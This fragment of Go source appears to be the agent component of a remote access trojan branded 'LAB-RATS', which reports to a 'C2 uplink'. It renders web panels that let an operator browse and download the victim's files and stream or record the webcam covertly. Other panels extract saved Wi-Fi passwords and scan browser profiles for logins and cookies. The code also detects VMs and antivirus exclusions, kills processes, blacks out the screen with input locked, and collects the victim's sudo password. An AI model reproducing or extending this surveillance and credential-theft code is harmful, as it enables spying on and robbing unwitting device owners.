  if (opticsStreamActive) toggleOpticsStream();
});

window.addEventListener('pagehide', function() {
  if (opticsStreamActive) toggleOpticsStream();
});

document.addEventListener('visibilitychange', function() {
  if (document.hidden && opticsStreamActive) {
    toggleOpticsStream();
  }
});

function refreshOptics() {
  if (!opticsStreamActive) return;
  fetch(getEndpointUrl('camera/frame?t=' + Date.now()))
  .then(r => r.text())
  .then(data => {
    if (!opticsStreamActive) return;
    if (data && data.startsWith('data:image')) {
      const feed = document.getElementById('optics-feed');
      const placeholder = document.getElementById('optics-placeholder');
      if (feed) {
        feed.src = data;
        feed.style.display = 'block';
      }
      if (placeholder) placeholder.style.display = 'none';
      const statusEl = document.getElementById('optics-status');
      if (statusEl && !statusEl.innerText.includes('RECORDING')) {
        statusEl.innerText = 'STATUS: STREAM_ACTIVE // LIVE_HD_OPTICS';
        statusEl.style.color = 'var(--neon-green)';
      }
    }
    if (opticsStreamActive) setTimeout(refreshOptics, 80);
  })
  .catch(() => {
    if (opticsStreamActive) setTimeout(refreshOptics, 300);
  });
}

function toggleOpticsStream() {
  const btn = document.getElementById('optics-toggle-btn');
  const placeholder = document.getElementById('optics-placeholder');
  const feed = document.getElementById('optics-feed');
  const statusEl = document.getElementById('optics-status');

  if (opticsStreamActive) {
    opticsStreamActive = false;
    fetch(getEndpointUrl('camera/stop'), { method: 'POST' }).catch(() => {});
    if (btn) {
      btn.innerText = 'START STREAM';
      btn.style.borderColor = 'var(--neon-green)';
      btn.style.color = 'var(--neon-green)';
      btn.style.background = 'rgba(57, 255, 20, 0.08)';
    }
    if (feed) {
      feed.src = '';
      feed.style.display = 'none';
    }
    if (placeholder) {
      placeholder.innerText = 'CAMERA FEED READY';
      placeholder.style.display = 'block';
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: STREAM_STOPPED // SCREEN_BLACK';
      statusEl.style.color = 'var(--danger)';
    }
  } else {
    opticsStreamActive = true;
    fetch(getEndpointUrl('camera/start'), { method: 'POST' }).catch(() => {});
    if (btn) {
      btn.innerText = 'STOP STREAM';
      btn.style.borderColor = 'var(--danger)';
      btn.style.color = 'var(--danger)';
      btn.style.background = 'rgba(255, 49, 49, 0.12)';
    }
    refreshOptics();
    if (statusEl) {
      statusEl.innerText = 'STATUS: STREAM_STARTING...';
      statusEl.style.color = 'var(--neon-cyan)';
    }
  }
}

function snapOpticsPhoto() {
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: CAPTURING_HIGH_RES_SNAP...';
    statusEl.style.color = 'var(--neon-cyan)';
  }
  fetch(getEndpointUrl('camera/photo'))
  .then(r => r.text())
  .then(data => {
    if (data && data.startsWith('data:image')) {
      const feed = document.getElementById('optics-feed');
      const placeholder = document.getElementById('optics-placeholder');
      if (feed) {
        feed.src = data;
        feed.style.display = 'block';
      }
      if (placeholder) placeholder.style.display = 'none';
      setTimeout(() => location.reload(), 1500);
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: PHOTO_CAPTURED_TO_VAULT';
      statusEl.style.color = 'var(--neon-cyan)';
    }
  })
  .catch(() => {});
}

function recordOpticsVideo() {
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: RECORDING_10S_VIDEO...';
    statusEl.style.color = 'var(--danger)';
  }
  if (!opticsStreamActive) toggleOpticsStream();
  setTimeout(() => {
    if (opticsStreamActive) toggleOpticsStream();
    if (statusEl) {
      statusEl.innerText = 'STATUS: VIDEO_RECORDING_SAVED';
      statusEl.style.color = 'var(--neon-green)';
    }
  }, 10000);
}
</script>
</body>
</html>`

	pageHtml = strings.Replace(pageHtml, "{{NAV_HEADER}}", navHeader, 1)
	pageHtml = strings.Replace(pageHtml, "{{VAULT_ROWS}}", vaultRows, 1)
	pageHtml = strings.Replace(pageHtml, "{{FOOTER}}", renderAgentFooter(), 1)
	return pageHtml
}

func renderFilesPage(targetDir string, key string) string {
	if targetDir == "" {
		if runtime.GOOS == "windows" {
			targetDir = "C:\\"
		} else {
			targetDir = "/"
		}
	}

	err := os.Chdir(targetDir)
	if err == nil {
		currentDir, _ = os.Getwd()
	} else {
		if runtime.GOOS == "windows" {
			currentDir = "C:\\"
		} else {
			currentDir = "/"
		}
	}

	files, _ := os.ReadDir(currentDir)
	navHeader := renderNavHeader("files", key)

	parentDir := filepath.Dir(currentDir)
	keyParam := ""
	if key != "" {
		keyParam = "&key=" + url.QueryEscape(key)
	}

	deviceIdParam := "&deviceId=" + url.QueryEscape(deviceID)

	isRootDir := (currentDir == "/" || currentDir == "C:\\" || currentDir == "C:/" || filepath.Dir(currentDir) == currentDir)

	filesListHtml := ""
	if !isRootDir {
		filesListHtml += fmt.Sprintf(`<tr class="file-row" style="border-bottom: 1px solid rgba(0,242,255,0.15);">
		<td style="padding: 8px 10px;"><a href="files?dir=%s%s%s" style="color:var(--neon-cyan); font-weight:bold; text-decoration:none; font-family: monospace;">📁 .. [Parent Directory]</a></td>
		<td style="padding: 8px 10px; color: #888; font-family: monospace;">--</td>
		<td style="padding: 8px 10px;"><a href="files?dir=%s%s%s" class="btn btn-small file-action-btn" style="border-color:var(--neon-cyan); color:var(--neon-cyan); background:rgba(0,242,255,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem;">UP</a></td>
	</tr>`, url.QueryEscape(parentDir), keyParam, deviceIdParam, url.QueryEscape(parentDir), keyParam, deviceIdParam)
	}

	for _, f := range files {
		info, _ := f.Info()
		fullPath := filepath.Join(currentDir, f.Name())

		if f.IsDir() {
			filesListHtml += fmt.Sprintf(`<tr class="file-row" data-name="%s" style="border-bottom: 1px solid rgba(0,242,255,0.1);">
				<td style="padding: 8px 10px;"><a href="files?dir=%s%s%s" style="color:var(--neon-cyan); font-weight:bold; text-decoration:none; font-family: monospace;">📁 %s/</a></td>
				<td style="padding: 8px 10px; color: #888; font-family: monospace;">--</td>
				<td style="padding: 8px 10px;"><a href="files?dir=%s%s%s" class="btn btn-small file-action-btn" style="border-color:var(--neon-cyan); color:var(--neon-cyan); background:rgba(0,242,255,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem;">OPEN</a></td>
			</tr>`, strings.ToLower(f.Name()), url.QueryEscape(fullPath), keyParam, deviceIdParam, f.Name(), url.QueryEscape(fullPath), keyParam, deviceIdParam)
		} else {
			sizeStr := "0 B"
			if info != nil {
				b := info.Size()
				if b < 1024 {
					sizeStr = fmt.Sprintf("%d B", b)
				} else if b < 1024*1024 {
					sizeStr = fmt.Sprintf("%.1f KB", float64(b)/1024.0)
				} else if b < 1024*1024*1024 {
					sizeStr = fmt.Sprintf("%.1f MB", float64(b)/(1024.0*1024.0))
				} else {
					sizeStr = fmt.Sprintf("%.1f GB", float64(b)/(1024.0*1024.0*1024.0))
				}
			}
			filesListHtml += fmt.Sprintf(`<tr class="file-row" data-name="%s" style="border-bottom: 1px solid rgba(0,242,255,0.1);">
				<td style="padding: 8px 10px; color: #fff; font-family: monospace;">📄 %s</td>
				<td style="padding: 8px 10px; color: #aaa; font-family: monospace;">%s</td>
				<td style="padding: 8px 10px; display: flex; gap: 4px;">
					<button onclick="viewFile('%s')" class="btn btn-small file-action-btn" style="border-color:var(--neon-cyan); color:var(--neon-cyan); background:rgba(0,242,255,0.08); padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">VIEW</button>
					<a href="files/download?file=%s%s%s" class="btn btn-small file-action-btn" style="border-color:var(--neon-green); color:var(--neon-green); background:rgba(57,255,20,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">DOWNLOAD</a>
				</td>
			</tr>`, strings.ToLower(f.Name()), f.Name(), sizeStr, url.QueryEscape(fullPath), url.QueryEscape(fullPath), keyParam, deviceIdParam)
		}
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
<title>LAB-RATS | FILES</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
.file-table { width:100%%; border-collapse:collapse; font-family: monospace; font-size: 0.8rem; text-align: left; }
.file-table th { padding:10px; color:var(--neon-cyan); font-family: 'Orbitron', sans-serif !important; border-bottom:1px solid rgba(0,242,255,0.3); }
.file-table td { padding:8px 10px; border-bottom:1px solid rgba(0,242,255,0.1); vertical-align: middle; }
@media (max-width: 768px) {
  .file-table th, .file-table td { padding: 6px 4px !important; font-size: 0.7rem !important; }
  .file-action-btn { padding: 3px 6px !important; font-size: 0.6rem !important; }
}
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); text-align: left !important; font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem;">DESKTOP_FILE_SYSTEM</h2>
    <p style="color:#aaa; font-size:0.8rem; margin-bottom:15px; font-family: monospace;">Active Directory: <b style="color:var(--neon-green);">%s</b></p>

    <div style="margin-bottom: 15px; display: flex; gap: 10px;">
      <input id="file-search-input" type="text" placeholder="search files & directories..." onkeyup="filterFiles()" style="background:#000; border:1px solid rgba(0,242,255,0.4); color:#fff; padding:10px 14px; border-radius:8px; width:100%%; outline:none; font-family: monospace; font-size: 0.8rem;">
    </div>

    <table class="file-table">
      <thead>
        <tr style="color:var(--neon-cyan); text-align:left; border-bottom:1px solid rgba(0,242,255,0.3);">
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Name</th>
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Size</th>
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Action</th>
        </tr>
      </thead>
      <tbody>
        %s
      </tbody>
    </table>
  </div>
</div>

<div id="file-view-modal" style="display:none; position:fixed; top:0; left:0; width:100vw; height:100vh; background:rgba(0,0,0,0.85); z-index:10000; align-items:center; justify-content:center; padding:20px;">
  <div style="background:#02080d; border:1px solid var(--neon-cyan); border-radius:12px; max-width:800px; width:100%%; max-height:80vh; display:flex; flex-direction:column; overflow:hidden;">
    <div style="padding:15px; border-bottom:1px solid rgba(0,242,255,0.3); display:flex; justify-content:space-between; align-items:center;">
      <span style="color:var(--neon-cyan); font-weight:bold; font-size:0.9rem;">FILE VIEW CONTENT</span>
      <button onclick="document.getElementById('file-view-modal').style.display='none'" class="btn btn-small" style="border-color:#555; color:#aaa;">CLOSE</button>
    </div>
    <div id="file-view-content" style="padding:20px; color:var(--terminal-green); font-family:'JetBrains Mono', monospace; font-size:0.75rem; line-height:1.5; overflow-y:auto; flex-grow:1; white-space:pre-wrap; word-break:break-all;"></div>
  </div>
</div>

<script>
function filterFiles() {
  const q = document.getElementById('file-search-input').value.toLowerCase().trim();
  const rows = document.querySelectorAll('.file-row');
  rows.forEach(r => {
    const name = r.getAttribute('data-name') || r.innerText.toLowerCase();
    if (!q || name.includes(q)) {
      r.style.display = '';
    } else {
      r.style.display = 'none';
    }
  });
}

function viewFile(encodedPath) {
  const modal = document.getElementById('file-view-modal');
  const body = document.getElementById('file-view-content');
  if (modal && body) {
    body.innerText = 'LOADING_FILE_CONTENT...';
    modal.style.display = 'flex';
    const currentParams = new URLSearchParams(window.location.search);
    let urlStr = 'files/view?file=' + encodedPath;
    const storedKey = sessionStorage.getItem('c2_passcode');
    if (currentParams.has('key')) {
      urlStr += '&key=' + encodeURIComponent(currentParams.get('key'));
    } else if (storedKey) {
      urlStr += '&key=' + encodeURIComponent(storedKey);
    }
    if (currentParams.has('deviceId')) urlStr += '&deviceId=' + encodeURIComponent(currentParams.get('deviceId'));

    fetch(urlStr)
    .then(r => r.text())
    .then(text => {
      body.innerText = text;
    })
    .catch(err => {
      body.innerText = '[ERROR] Failed to load file content: ' + err;
    });
  }
}
</script>
%s
</body>
</html>`, navHeader, currentDir, filesListHtml, renderAgentFooter())
}

func renderDevicePage(key string) string {
	navHeader := renderNavHeader("device", key)

	hostname, _ := os.Hostname()
	usr, _ := user.Current()
	username := "N/A"
	userHome := "N/A"
	if usr != nil {
		username = usr.Username
		userHome = usr.HomeDir
	}

	exePath, _ := os.Executable()
	pid := os.Getpid()
	cpuCores := runtime.NumCPU()
	goVer := runtime.Version()
	telem := getSystemTelemetry()
	wifiData := getWiFiCredentials()
	securityInfo := getSecurityDefenses()
	arpData := getArpCache()

	isVM, vmDesc := isVirtualEnvironment()
	vmColor := "var(--neon-green)"
	if isVM {
		vmColor = "var(--danger)"
	}

	isElevated := false
	sudoMutex.Lock()
	if currentSudoPass != "" || os.Geteuid() == 0 {
		isElevated = true
	}
	sudoMutex.Unlock()

	privTelem := getPrivilegedTelemetry(isElevated)

	privilegeStr := "USER (STANDARD)"
	privColor := "var(--neon-yellow)"
	sudoHwStyle := "border-color: var(--danger) !important; color: var(--danger) !important; background: rgba(255, 49, 49, 0.1) !important;"
	sudoHwText := "ELEVATE ROOT"
	if isElevated {
		privilegeStr = "ROOT / ADMINISTRATOR (ELEVATED)"
		privColor = "var(--danger)"
		sudoHwStyle = "border-color: var(--neon-green) !important; color: var(--neon-green) !important; background: rgba(57, 255, 20, 0.15) !important; font-weight: bold;"
		sudoHwText = "ROOT ACTIVE"
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
<title>LAB-RATS | HARDWARE</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
.telemetry-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 20px; width: 100%%; box-sizing: border-box; }
.telemetry-card { background: rgba(0,0,0,0.5); border: 1px solid rgba(0, 242, 255, 0.3); border-radius: 12px; padding: 20px; box-sizing: border-box; }
.telemetry-item { margin-bottom: 12px; font-family: 'JetBrains Mono', monospace; font-size: 0.8rem; line-height: 1.5; }
.telemetry-label { color: var(--neon-cyan); font-weight: bold; font-size: 0.72rem; letter-spacing: 1px; text-transform: uppercase; margin-bottom: 3px; }
.telemetry-val { color: #fff; word-break: break-all; }
@media (max-width: 800px) { .telemetry-grid { grid-template-columns: 1fr !important; } }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); text-align: left !important; font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem; margin-bottom: 20px;">HARDWARE_TELEMETRY <span class="info-trigger" onclick="showInfo(event, 'HARDWARE_TELEMETRY', 'Real-time CPU, RAM, disk usage, network interfaces, process lists, and hardware specifications.')">INFO</span></h2>

    <div class="telemetry-grid">
      <div class="telemetry-card">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding-bottom: 8px;">SYSTEM &amp; CPU ARCHITECTURE <span class="info-trigger" onclick="showInfo(event, 'CPU_ARCHITECTURE', 'Processor brand, logical core count, operating system kernel build, hostname, and system uptime telemetry.')">INFO</span></div>
        <div class="telemetry-item"><div class="telemetry-label">DEVICE IDENTIFIER</div><div class="telemetry-val" style="color:var(--neon-cyan); font-weight:bold;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">OPERATING SYSTEM</div><div class="telemetry-val">%s / %s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">OS BUILD / KERNEL</div><div class="telemetry-val" style="color:var(--neon-green);">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">HOSTNAME</div><div class="telemetry-val">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">CPU MODEL / BRAND</div><div class="telemetry-val" style="color:#fff;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">CPU LOGICAL CORES</div><div class="telemetry-val" style="color:var(--neon-green);">%d LOGICAL CORES</div></div>
        <div class="telemetry-item"><div class="telemetry-label">SYSTEM UPTIME</div><div class="telemetry-val">%s</div></div>
      </div>

      <div class="telemetry-card">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding: 0 0 8px 0;">MEMORY, STORAGE &amp; ENVIRONMENT <span class="info-trigger" onclick="showInfo(event, 'MEMORY_ENVIRONMENT', 'System RAM capacity, primary disk storage space, sandbox/VM integrity status, active user account, and process security privilege level.')">INFO</span></div>
        <div class="telemetry-item"><div class="telemetry-label">TOTAL SYSTEM RAM</div><div class="telemetry-val" style="color:var(--neon-green); font-weight:bold;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">PRIMARY DISK CAPACITY</div><div class="telemetry-val">TOTAL: %s &nbsp;//&nbsp; FREE: <span style="color:var(--neon-green);">%s</span></div></div>
        <div class="telemetry-item"><div class="telemetry-label">ENVIRONMENT INTEGRITY</div><div class="telemetry-val" style="color:%s; font-weight:bold;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">RUNTIME COMPILER</div><div class="telemetry-val">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">ACTIVE ACCOUNT</div><div class="telemetry-val">%s (HOME: %s)</div></div>
        <div class="telemetry-item"><div class="telemetry-label">SECURITY PRIVILEGE</div><div class="telemetry-val" style="color:%s; font-weight:bold;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">PROCESS ID (PID)</div><div class="telemetry-val">PID %d</div></div>
        <div class="telemetry-item"><div class="telemetry-label">EXECUTABLE BINARY</div><div class="telemetry-val" style="font-size: 0.7rem; opacity: 0.8;">%s</div></div>
      </div>
    </div>

    <!-- Live Process Explorer Card -->
    <div class="telemetry-card" style="margin-top: 20px;">
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding-bottom: 8px;">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold;">LIVE PROCESS EXPLORER &amp; TASK MANAGER <span class="info-trigger" onclick="showInfo(event, 'PROCESS_MANAGER', 'View active background processes and terminate specific PIDs on target host.')">INFO</span></div>
        <input type="text" id="proc-search-input" oninput="renderProcTable(window.allProcs||[])" placeholder="Search PID or Name..." style="padding:5px 12px; background:#000; border:1px solid rgba(0,242,255,0.4); color:#fff; border-radius:6px; font-size:0.7rem; font-family:monospace; outline:none; width:180px;">
      </div>
      <div style="overflow-x:auto; max-height:360px;">
        <table style="width:100%%; border-collapse:collapse; font-size:0.75rem;">
          <thead>
            <tr style="border-bottom:1px solid rgba(0,242,255,0.2); color:var(--neon-cyan); text-align:left; font-family:monospace;">
              <th style="padding:6px 10px;">PID</th>
              <th style="padding:6px 10px;">PROCESS NAME</th>
              <th style="padding:6px 10px;">CPU %%</th>
              <th style="padding:6px 10px;">MEMORY</th>
              <th style="padding:6px 10px;">USER</th>
              <th style="padding:6px 10px;">ACTION</th>
            </tr>
          </thead>
          <tbody id="proc-table-body">
            <tr><td colspan="6" style="color:#888; text-align:center; padding:15px;">LOADING PROCESS TABLE...</td></tr>
          </tbody>
        </table>
      </div>
    </div>

    <!-- Browser Intelligence Card -->
    <div class="telemetry-card" style="margin-top: 20px;">
      <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding-bottom: 8px;">STORED BROWSER PROFILES &amp; INTELLIGENCE <span class="info-trigger" onclick="showInfo(event, 'BROWSER_INTELLIGENCE', 'Detect active browser profiles, stored login databases, cookies, and user credentials.')">INFO</span></div>
      <div style="overflow-x:auto;">
        <table style="width:100%%; border-collapse:collapse; font-size:0.75rem;">
          <thead>
            <tr style="border-bottom:1px solid rgba(0,242,255,0.2); color:var(--neon-cyan); text-align:left; font-family:monospace;">
              <th style="padding:8px;">BROWSER</th>
              <th style="padding:8px;">PROFILE</th>
              <th style="padding:8px;">ACTIVE USER</th>
              <th style="padding:8px;">PROFILE PATH &amp; STATUS</th>
            </tr>
          </thead>
          <tbody id="browser-intel-body">
            <tr><td colspan="4" style="color:#888; text-align:center; padding:15px;">SCANNING BROWSER PROFILES...</td></tr>
          </tbody>
        </table>
      </div>
    </div>

    <div class="telemetry-grid" style="margin-top: 20px;">
      <div class="telemetry-card">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding: 0 0 8px 0;">SAVED WI-FI PROFILES &amp; PASSWORDS <span class="info-trigger" onclick="showInfo(event, 'WIFI_CREDENTIALS', 'Extract saved Wi-Fi network names (SSID) and cleartext WPA2/WPA3 pre-shared keys.')">INFO</span></div>
        <div class="telemetry-item">
          <div class="telemetry-label">EXTRACTED WI-FI CREDENTIALS</div>
          <pre style="color:var(--neon-green); font-size:0.75rem; white-space:pre-wrap; margin:0; word-break:break-all; background:rgba(0,0,0,0.4); padding:10px; border-radius:6px; border:1px solid rgba(57,255,20,0.2);">%s</pre>
        </div>
      </div>

      <div class="telemetry-card">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding: 0 0 8px 0;">ENDPOINT SECURITY &amp; DEFENSES <span class="info-trigger" onclick="showInfo(event, 'SECURITY_DEFENSES', 'Query active antivirus products, Windows Defender status, macOS Gatekeeper, FileVault, and Linux SELinux/UFW firewall status.')">INFO</span></div>
        <div class="telemetry-item">
          <div class="telemetry-label">OS SECURITY & ANTIVIRUS STATUS</div>
          <div class="telemetry-val" style="color:var(--neon-green); font-weight:bold;">%s</div>
        </div>
        <div class="telemetry-item" style="margin-top:15px;">
          <div class="telemetry-label">LOCAL LAN SUBNET & ARP NEIGHBORS</div>
          <pre style="color:#aaa; font-size:0.7rem; white-space:pre-wrap; margin:0; word-break:break-all; background:rgba(0,0,0,0.4); padding:8px; border-radius:6px;">%s</pre>
        </div>
      </div>
    </div>

    <div class="telemetry-card" style="margin-top: 20px;">
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding-bottom: 8px;">
        <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold;">ELEVATED SYSTEM INTELLIGENCE &amp; PRIVILEGED ACCOUNTS <span class="info-trigger" onclick="showInfo(event, 'PRIVILEGED_INTELLIGENCE', 'Query local user accounts, Windows Defender exclusions, open listening ports, and system routing tables.')">INFO</span></div>
        <button id="sudo-btn-hw" type="button" onclick="elevateRootHardware()" class="btn btn-small" style="%s padding:4px 12px !important; font-size:0.65rem !important; border-radius: 6px !important; font-family:'Orbitron', sans-serif !important;">%s</button>
      </div>
      <div style="display:grid; grid-template-columns: 1fr 1fr; gap: 15px;">
        <div class="telemetry-item">
          <div class="telemetry-label">LOCAL SYSTEM USER ACCOUNTS</div>
          <div class="telemetry-val" style="color:var(--neon-cyan); font-size:0.75rem;">%s</div>
        </div>
        <div class="telemetry-item">
          <div class="telemetry-label">PRIVILEGED RULES / DEFENDER EXCLUSIONS</div>
          <div class="telemetry-val" style="color:var(--neon-green); font-size:0.75rem;">%s</div>
        </div>
      </div>
      <div class="telemetry-item" style="margin-top: 10px;">
        <div class="telemetry-label">ACTIVE SYSTEM LISTENING SOCKETS (OPEN PORTS)</div>
        <pre style="color:#fff; font-size:0.7rem; white-space:pre-wrap; margin:0; word-break:break-all; background:rgba(0,0,0,0.4); padding:8px; border-radius:6px;">%s</pre>
      </div>
      <div class="telemetry-item" style="margin-top: 10px;">
        <div class="telemetry-label">DEFAULT NETWORK GATEWAY & SYSTEM ROUTES</div>
        <div class="telemetry-val" style="color:#aaa; font-size:0.75rem;">%s</div>
      </div>
    </div>

    <div class="telemetry-card" style="margin-top: 20px;">
      <div style="font-size: 0.85rem; color: var(--neon-cyan); font-weight: bold; margin-bottom: 15px; border-bottom: 1px solid rgba(0,242,255,0.3); padding: 0 0 8px 0;">NETWORK &amp; HARDWARE INTERFACES <span class="info-trigger" onclick="showInfo(event, 'NETWORK_INTERFACES', 'Local IPv4/IPv6 addresses, MAC addresses, and active physical network interface adapters.')">INFO</span></div>
      <div style="display:grid; grid-template-columns: 1fr 1fr; gap: 15px;">
        <div class="telemetry-item"><div class="telemetry-label">LOCAL ENDPOINT IP</div><div class="telemetry-val" style="color:var(--neon-cyan); font-weight:bold;">%s</div></div>
        <div class="telemetry-item"><div class="telemetry-label">HARDWARE MAC ADDRESS(ES)</div><div class="telemetry-val" style="color:var(--neon-green); font-size:0.75rem;">%s</div></div>
      </div>
      <div class="telemetry-item" style="margin-top: 5px;"><div class="telemetry-label">ACTIVE NETWORK ADAPTERS</div><div class="telemetry-val" style="font-size:0.75rem;">%s</div></div>
    </div>

    <div style="margin-top: 20px; padding: 15px; background: rgba(0,0,0,0.6); border-radius: 10px; border: 1px solid rgba(0,242,255,0.25); font-family: 'JetBrains Mono', monospace; font-size: 0.75rem; color: #aaa;">
      <span style="color:var(--neon-cyan); font-weight:bold;">TARGET C2 UPLINK:</span> %s &nbsp;//&nbsp; <span style="color:var(--neon-green); font-weight:bold;">STATUS: ONLINE (ACTIVE)</span>
    </div>
  </div>
</div>

<div id="sudo-modal-hw" style="display:none; position:fixed; top:0; left:0; width:100vw; height:100vh; background:rgba(0,0,0,0.85); backdrop-filter:blur(10px); z-index:99999; justify-content:center; align-items:center; padding:20px; box-sizing:border-box !important;">
  <div style="background:#02080d; border:2px solid var(--danger); border-radius:14px; padding:25px; width:90%%; max-width:420px; box-shadow:0 0 30px rgba(255,49,49,0.3); text-align:center; box-sizing:border-box !important;">
    <div style="color:var(--danger); font-family:'Orbitron', sans-serif !important; font-weight:bold; font-size:1.1rem; margin-bottom:12px;">⚡ ELEVATE TO ROOT (SUDO)</div>
    <div style="color:#aaa; font-size:0.75rem; font-family:monospace; margin-bottom:20px; line-height:1.4;">Enter target device root / administrator password to unlock elevated system intelligence & privileges:</div>
    <input type="password" id="sudo-pass-hw" placeholder="enter sudo / root password..." onkeydown="if(event.key==='Enter') submitSudoPassHw()" style="width:100%% !important; max-width:100%% !important; box-sizing:border-box !important; padding:12px; background:#000; border:1px solid rgba(255,49,49,0.5); color:#fff; font-family:monospace; font-size:0.85rem; border-radius:8px; outline:none; text-align:center !important; margin:0 0 20px 0 !important;">
    <div style="display:flex; gap:10px; justify-content:center;">
      <button type="button" onclick="submitSudoPassHw()" class="btn btn-small" style="border-color:var(--danger) !important; color:var(--danger) !important; background:rgba(255,49,49,0.15) !important; padding:8px 20px !important; font-size:0.75rem !important; flex:1 !important; font-family:'Orbitron', sans-serif !important;">SUBMIT PASS</button>
      <button type="button" onclick="closeSudoModalHw()" class="btn btn-small" style="border-color:#555 !important; color:#aaa !important; background:transparent !important; padding:8px 16px !important; font-size:0.75rem !important; flex:1 !important; font-family:'Orbitron', sans-serif !important;">CANCEL</button>
    </div>
  </div>
</div>

<script>
window.allProcs = [];

function getEndpointUrl(endpoint) {
  let base = window.location.pathname;
  if (base.endsWith('/')) base = base.slice(0, -1);
  if (base.endsWith('/device') || base.endsWith('/hardware')) {
    base = base.substring(0, base.lastIndexOf('/'));
  }
  let url = (base ? base : '') + '/' + endpoint;
  const currentParams = new URLSearchParams(window.location.search);
  const storedKey = sessionStorage.getItem('c2_passcode');
  const params = [];
  if (currentParams.has('key')) {
    params.push('key=' + encodeURIComponent(currentParams.get('key')));
  } else if (storedKey) {
    params.push('key=' + encodeURIComponent(storedKey));
  }
  if (currentParams.has('deviceId')) {
    params.push('deviceId=' + encodeURIComponent(currentParams.get('deviceId')));
  }
  if (params.length > 0) {
    url += (url.includes('?') ? '&' : '?') + params.join('&');
  }
  return url;
}

function toggleBlackout(enable) {
  const badge = document.getElementById('blackout-badge');
  const endpoint = enable ? 'device/blackout' : 'device/unblackout';
  if (badge) {
    badge.innerText = enable ? 'STATUS: BLACKOUT ACTIVE [INPUT LOCKED]' : 'STATUS: DISPLAY ACTIVE';
    badge.style.color = enable ? 'var(--danger)' : 'var(--neon-green)';
  }
  fetch(getEndpointUrl(endpoint), { method: 'POST' })
  .then(r => r.json())
  .catch(() => {});
}

function loadProcesses() {
  const tbody = document.getElementById('proc-table-body');
  fetch(getEndpointUrl('device/processes'))
  .then(r => r.json())
  .then(procs => {
    window.allProcs = procs || [];
    renderProcTable(window.allProcs);
  })
  .catch(err => {
    if (tbody) tbody.innerHTML = '<tr><td colspan="6" style="color:var(--danger); text-align:center; padding:15px;">FAILED TO LOAD PROCESSES: ' + err + '</td></tr>';
  });
}

function renderProcTable(procs) {
  const tbody = document.getElementById('proc-table-body');
  const qInput = document.getElementById('proc-search-input');
  const query = (qInput ? qInput.value.toLowerCase().trim() : '');

  if (!tbody) return;
  if (!procs || procs.length === 0) {
    tbody.innerHTML = '<tr><td colspan="6" style="color:#888; text-align:center; padding:15px;">NO MATCHING ACTIVE PROCESSES FOUND.</td></tr>';
    return;
  }

  let html = '';
  procs.forEach(p => {
    const nameStr = (p.name || '').toLowerCase();
    const pidStr = (p.pid || '').toString();
    if (query && !nameStr.includes(query) && !pidStr.includes(query)) {
      return;
    }
    const cpuStr = (p.cpu !== undefined) ? (p.cpu + '') : '0%%';
    const memStr = p.memory || 'N/A';
    const userStr = p.user || 'USER';

